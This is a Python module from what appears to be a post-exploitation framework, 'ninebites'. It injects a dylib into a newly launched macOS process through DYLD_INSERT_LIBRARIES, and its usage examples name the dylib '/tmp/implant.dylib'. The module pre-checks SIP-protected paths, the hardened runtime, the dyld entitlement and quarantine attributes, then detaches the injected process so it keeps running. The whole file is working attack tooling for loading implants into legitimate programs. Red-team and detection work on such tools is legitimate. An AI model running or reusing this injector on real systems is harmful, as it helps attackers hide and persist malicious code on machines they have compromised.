#!/usr/bin/env python3
"""Inject a dylib at process launch using DYLD_INSERT_LIBRARIES.

Launches `binary` (with optional `args`) with DYLD_INSERT_LIBRARIES=<dylib> in
its environment so the dynamic loader loads the dylib at startup. This is
injection into a newly launched process. It cannot attach to an already running
pid. The loader ignores DYLD_INSERT_LIBRARIES for SIP protected binaries and
binaries with the hardened runtime, so both are pre-checked and reported.

Run directly:
    python3 modules/post/actions/injection_dyld_insert_libraries.py dylib=/tmp/implant.dylib binary=/usr/local/bin/tool

Run via framework:
    python3 9bites_framework.py run post/actions/injection_dyld_insert_libraries dylib=/tmp/implant.dylib binary=/usr/local/bin/tool

Call from a module:
    from ninebites import run_module
    run_module("post/actions/injection_dyld_insert_libraries", dylib="/tmp/implant.dylib", binary="/usr/local/bin/tool")
"""

import os
import re
import shlex
import stat
import subprocess
import sys
import tempfile
import time

sys.path.insert(
    0,
    os.path.join(os.path.dirname(os.path.abspath(__file__)),
                 "..", "..", "..", "lib"),
)
sys.dont_write_bytecode = True

from ninebites import (
    CODESIGN,
    XATTR,
    log_info,
    log_success,
    log_warning,
    module_output,
    paint,
)

NAME = "injection_dyld_insert_libraries"
DESCRIPTION = (
    "Launch `binary` with DYLD_INSERT_LIBRARIES=<dylib> so the dylib is "
    "loaded at process startup. Pre-checks SIP-protected paths and hardened "
    "runtime (no injection into already-running pids)."
)
AUTHOR = "Frederick Kaludis (@Coiffeur0x90)"

SIP_DIRS = ("/System", "/usr", "/bin", "/sbin", "/Library/Apple")
HARDENED_RUNTIME_FLAG = 0x10000
ALLOW_DYLD_ENV_ENTITLEMENT = (
    "com.apple.security.cs.allow-dyld-environment-variables"
)

# Fat: cafebabe / cafebabf big-endian; thin: feedface / feedfacf stored
# little-endian on-disk for current architectures.
MACHO_MAGICS_BE = (0xCAFEBABE, 0xCAFEBABF)
MACHO_MAGICS_LE = (0xFEEDFACE, 0xFEEDFACF)


def _as_float(value, name, minimum, maximum):
    number = float(value)
    if not minimum <= number <= maximum:
        raise ValueError(
            f"{name} must be between {minimum} and {maximum}")
    return number


def _regular_file(path):
    stat_result = os.lstat(path)
    return (
        not os.path.islink(path) and stat.S_ISREG(stat_result.st_mode)
    )


def _is_macho(path):
    try:
        with open(path, "rb") as handle:
            head = handle.read(4)
    except OSError:
        return False
    if len(head) != 4:
        return False
    return (
        int.from_bytes(head, "big") in MACHO_MAGICS_BE
        or int.from_bytes(head, "little") in MACHO_MAGICS_LE
    )


def _is_sip_protected(path):
    real_path = os.path.realpath(path)
    protected = any(
        real_path == directory or real_path.startswith(directory + "/")
        for directory in SIP_DIRS
    )
    if real_path == "/usr/local" or real_path.startswith("/usr/local/"):
        protected = False
    return protected


def _codesign_flags(path):
    """-> (hardened_runtime, allow_dyld_environment_variables)."""
    try:
        result = subprocess.run(
            [CODESIGN, "-d", "--entitlements", ":-", "-vv", path],
            capture_output=True,
            text=True,
            timeout=30,
            check=False,
        )
    except (OSError, subprocess.TimeoutExpired):
        return None
    text = result.stdout + result.stderr
    hardened = False
    flags_match = re.search(
        r"\bflags=0x([0-9a-f]+)(?:\(([^)]*)\))?", text, re.IGNORECASE
    )
    if flags_match:
        flag_value = int(flags_match.group(1), 16)
        flag_names = {
            name.strip().lower()
            for name in (flags_match.group(2) or "").split(",")
        }
        hardened = bool(flag_value & HARDENED_RUNTIME_FLAG) or (
            "runtime" in flag_names
        )
    allow_dyld_env = ALLOW_DYLD_ENV_ENTITLEMENT in text
    return hardened, allow_dyld_env


def _has_quarantine(path):
    try:
        result = subprocess.run(
            [XATTR, "-p", "com.apple.quarantine", path],
            capture_output=True,
            text=True,
            timeout=10,
            check=False,
        )
    except (OSError, subprocess.TimeoutExpired):
        return False
    # xattr -p exits 1 when the attribute is absent.
    return result.returncode == 0


def _validate_dylibs(dylib):
    """Validate every colon-separated entry of DYLD_INSERT_LIBRARIES."""
    entries = [entry for entry in str(dylib).split(":") if entry.strip()]
    if not entries:
        return [], "dylib must not be empty"
    resolved = []
    for entry in entries:
        try:
            path = os.path.realpath(entry)
        except (TypeError, ValueError, OSError) as e:
            return [], f"invalid dylib path {entry!r}: {e}"
        if not os.path.isfile(path) or not _regular_file(path):
            return [], f"dylib not found or not a regular file: {entry}"
        if not _is_macho(path):
            return [], f"dylib is not a Mach-O image: {entry}"
        resolved.append(path)
    return resolved, ""


def _validate_binary(binary):
    try:
        path = os.path.realpath(binary)
    except (TypeError, ValueError, OSError) as e:
        return "", f"invalid binary path {binary!r}: {e}"
    if not os.path.isfile(path) or not _regular_file(path):
        return "", f"binary not found or not a regular file: {binary}"
    if not os.access(path, os.X_OK):
        return "", f"binary is not executable: {binary}"
    return path, ""


def _preflight_binary(path):
    """Collect non-blocking warnings for paths the loader will protect."""
    warnings = []
    if _is_sip_protected(path):
        warnings.append(
            "binary is on a SIP-protected location "
            "(dyld strips DYLD_* variables)"
        )
    flags = _codesign_flags(path)
    if flags is not None:
        hardened, allow_dyld_env = flags
        if hardened and not allow_dyld_env:
            warnings.append(
                "binary uses the hardened runtime without "
                f"{ALLOW_DYLD_ENV_ENTITLEMENT}"
            )
    if not _is_macho(path):
        warnings.append(
            "binary is not a Mach-O image; DYLD_INSERT_LIBRARIES would apply "
            "to the script interpreter (SIP-protected system shells strip it)"
        )
    return warnings


@module_output(NAME)
def run(dylib="", binary="", args="", grace_seconds=5):
    try:
        grace_seconds = _as_float(grace_seconds, "grace_seconds", 0, 60)
    except (TypeError, ValueError) as e:
        log_warning(f"Injection: {e}")
        return {"injected": False, "error": str(e)}

    dylib = str(dylib).strip()
    binary = str(binary).strip()
    if not dylib or not binary:
        log_warning(
            "Usage: dylib=<path-to-dylib> binary=<path-to-binary> "
            "[args=<quoted arguments>] [grace_seconds=<0-60>]"
        )
        return {"injected": False, "error": "dylib and binary are required"}

    dylibs, error = _validate_dylibs(dylib)
    if error:
        log_warning(f"Injection: {error}")
        return {"injected": False, "error": error}
    binary_path, error = _validate_binary(binary)
    if error:
        log_warning(f"Injection: {error}")
        return {"injected": False, "error": error}

    for warning in _preflight_binary(binary_path):
        log_warning(f"Injection: {warning}")
    for path in dylibs:
        if _has_quarantine(path):
            log_warning(
                f"Injection: dylib carries a quarantine attribute "
                f"(Gatekeeper may refuse to load it): {path}"
            )

    try:
        arguments = shlex.split(str(args)) if str(args).strip() else []
    except ValueError as e:
        log_warning(f"Injection: invalid args: {e}")
        return {"injected": False, "error": f"invalid args: {e}"}

    environment = os.environ.copy()
    environment["DYLD_INSERT_LIBRARIES"] = ":".join(dylibs)

    # The new session detaches the child from this controlling terminal, so
    # an interactive target keeps running after the module returns. stderr
    # lands in an unlinked temporary file: readable for this diagnosis if the
    # child dies at load time, reclaimed by the filesystem otherwise.
    try:
        stderr_file = tempfile.TemporaryFile()
    except OSError as e:
        log_warning(f"Injection: could not allocate stderr log: {e}")
        return {"injected": False, "error": str(e)}
    try:
        process = subprocess.Popen(
            [binary_path] + arguments,
            env=environment,
            stdout=subprocess.DEVNULL,
            stderr=stderr_file,
            stdin=subprocess.DEVNULL,
            start_new_session=True,
            close_fds=True,
        )
    except OSError as e:
        stderr_file.close()
        log_warning(f"Injection: launch failed: {e}")
        return {"injected": False, "error": str(e)}

    deadline = time.monotonic() + grace_seconds
    returncode = None
    while time.monotonic() < deadline:
        returncode = process.poll()
        if returncode is not None:
            break
        time.sleep(0.1)

    if returncode is None:
        stderr_file.close()
        log_success(
            f"Injection: launched {binary_path} as pid "
            f"{paint(str(process.pid), 'green')} with DYLD_INSERT set"
        )
        log_info(
            f"Inject: verify with: /usr/bin/vmmap {process.pid} | grep -i "
            f"{os.path.basename(dylibs[0])}"
        )
        return {
            "injected": True,
            "pid": process.pid,
            "binary": binary_path,
            "dylib": ":".join(dylibs),
            "returncode": None,
        }

    diagnostics = ""
    try:
        stderr_file.seek(0)
        diagnostics = stderr_file.read(4096).decode(errors="replace").strip()
    except OSError:
        pass
    finally:
        stderr_file.close()

    if returncode == 0:
        log_info(
            f"Injection: {binary_path} ran to completion (exit 0) with "
            "DYLD_INSERT_LIBRARIES set"
        )
        return {
            "injected": True,
            "pid": None,
            "binary": binary_path,
            "dylib": ":".join(dylibs),
            "returncode": 0,
        }

    error = diagnostics or f"process exited with status {returncode}"
    log_warning(f"Injection: process exited prematurely: {error}")
    return {
        "injected": False,
        "pid": process.pid,
        "binary": binary_path,
        "dylib": ":".join(dylibs),
        "returncode": returncode,
        "error": error,
    }


def _arguments_from_argv():
    kwargs = {}
    for argument in sys.argv[1:]:
        key, separator, value = argument.partition("=")
        if separator and key.strip():
            kwargs[key.strip()] = value
    return kwargs


if __name__ == "__main__":
    run(**_arguments_from_argv())
